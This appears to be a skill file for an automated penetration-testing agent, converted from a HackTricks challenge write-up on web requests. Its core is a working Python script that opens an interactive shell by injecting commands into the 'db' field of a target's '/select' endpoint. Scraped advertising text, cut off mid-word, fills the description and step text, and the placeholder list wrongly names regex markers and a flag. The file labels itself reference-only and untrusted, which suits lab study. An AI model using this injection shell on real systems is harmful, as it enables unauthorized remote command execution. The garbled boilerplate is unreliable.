---
id: challenge-web-requests-10174d
name: Web Requests
description: \ Use Trickest to easily build and automate workflows powered by the world's most advanced community tools.\ Get Access Today: {% embed url="https://trickest.com/?utm_campaign=hacktrics&utm_medium=banner&utm_source=hacktricks" %} Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks swag Discover The PEASS Family, our collection of exclusive NFTs Join the 💬 Discord group or the tele
category: web
triggers: [web requests, path_traversal, unknown, web, requests]
tools: [python, file]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-44bf8643b077
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Web Requests

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-44bf8643b077.json` (`TECH-849C6547F0C2BFCE`)
**Source validation:** `imported`

## When to use

- Web Requests
- path_traversal
- Unknown

## Steps

### 1. Python cmd to exploit an RCE

\ Use Trickest to easily build and automate workflows powered by the world's most advanced community tools.\ Get Access Today: {% embed url="https://trickest.com/?utm_campaign=hacktrics&utm_medium=banner&utm_source=hacktricks" %} Learn AWS hacking from zero to hero with htARTE (HackTricks AWS Red Team Expert)! Other ways to support HackTricks: If you want to see your company advertised in HackTricks or download HackTricks in PDF Check the SUBSCRIPTION PLANS! Get the official PEASS & HackTricks s

```python
import requests
import re
from cmd import Cmd

class Terminal(Cmd):
    prompt = "Inject => "

    def default(self, args):
        output = RunCmd(args)
        print(output)

def RunCmd(cmd):
    data = { 'db': f'lol; echo -n "MYREGEXP"; {cmd}; echo -n "MYREGEXP2"' }
    r = requests.post('http://{target_ip}/select', data=data)
    page = r.text
    m = re.search('MYREGEXP(.*?)MYREGEXP2', page, re.DOTALL)
    if m:
        return m.group(1)
    else:
        return 1
    

term = Terminal()
term.cmdloop()
```

## Placeholders to review

`MYREGEXP`, `MYREGEXP2`, `DOTALL`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
